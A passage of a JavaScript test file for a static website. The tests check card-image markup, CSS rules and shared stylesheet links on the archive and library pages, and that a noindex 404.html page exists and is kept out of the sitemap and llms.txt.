  assert.ok(seo.renderCardMedia('/images/cards/x.webp').includes('src="/images/cards/x.webp"'));
});

test('card-media images beat the article img margin rule used by case cards', () => {
  const css = fs.readFileSync(path.join(seo.ROOT, 'styles.css'), 'utf8');
  assert.ok(/\.card-media img\s*\{[\s\S]*?margin:\s*0/.test(css), 'case cards are <article>; card-media imgs need margin: 0');
  assert.ok(/prefers-reduced-motion:\s*reduce/.test(css), 'hover zoom must respect reduced motion');
});

test('archive and library pages load the shared Braun stylesheet', () => {
  for (const rel of [
    'archive.html',
    'library.html',
    'library/notes/index.html',
    'library/the-psychology-of-money/index.html'
  ]) {
    const html = fs.readFileSync(path.join(seo.ROOT, rel), 'utf8');
    assert.ok(html.includes('href="/styles.css"'), `${rel} missing /styles.css`);
    assert.ok(html.includes('site-sidebar'), `${rel} missing Braun sidebar`);
    assert.ok(!html.includes('background: #0a0a0a'), `${rel} still has dark body background`);
  }
  const archiveTpl = fs.readFileSync(path.join(__dirname, 'update-posts.js'), 'utf8');
  assert.ok(archiveTpl.includes('href="/styles.css"'), 'archive generator missing styles.css');
  const libraryTpl = fs.readFileSync(path.join(__dirname, 'update-library.js'), 'utf8');
  assert.strictEqual((libraryTpl.match(/href="\/styles\.css"/g) || []).length, 3, 'library generators missing styles.css');
});

// Cloudflare Pages serves index.html with a 200 for every unknown path when the
// site has no top-level 404.html. Google reads that as a soft 404 and can index
// junk URLs as copies of the homepage.
section('404 page');

const NOT_FOUND = path.join(seo.ROOT, '404.html');

test('404.html exists at the site root', () => {
  assert.ok(fs.existsSync(NOT_FOUND), '404.html is missing; unknown URLs will return the homepage with a 200');
});

test('404.html is noindex and carries no canonical or SEO block', () => {
  const html = fs.readFileSync(NOT_FOUND, 'utf8');
  assert.ok(/<meta name="robots" content="noindex">/.test(html), 'missing noindex');
  assert.ok(!html.includes('rel="canonical"'), 'a 404 page must not declare a canonical');
  assert.ok(!html.includes('seo:start'), 'update-seo.js must skip 404.html');
});

test('404.html loads its stylesheet from the root, since it is served at any depth', () => {
  const html = fs.readFileSync(NOT_FOUND, 'utf8');
  assert.ok(html.includes('href="/styles.css"'), 'stylesheet path must be root-absolute');
});

test('404.html is not listed in the sitemap or llms.txt', () => {
  for (const f of ['sitemap.xml', 'llms.txt']) {
    const body = fs.readFileSync(path.join(seo.ROOT, f), 'utf8');
    assert.ok(!/\/404(\.html)?\b/.test(body), `${f} lists the 404 page`);
  }
});

// ---------------------------------------------------------------------------
run().then(() => {
  console.log(`\n${passed} passed, ${failed} failed\n`);
  process.exit(failed === 0 ? 0 : 1);
});
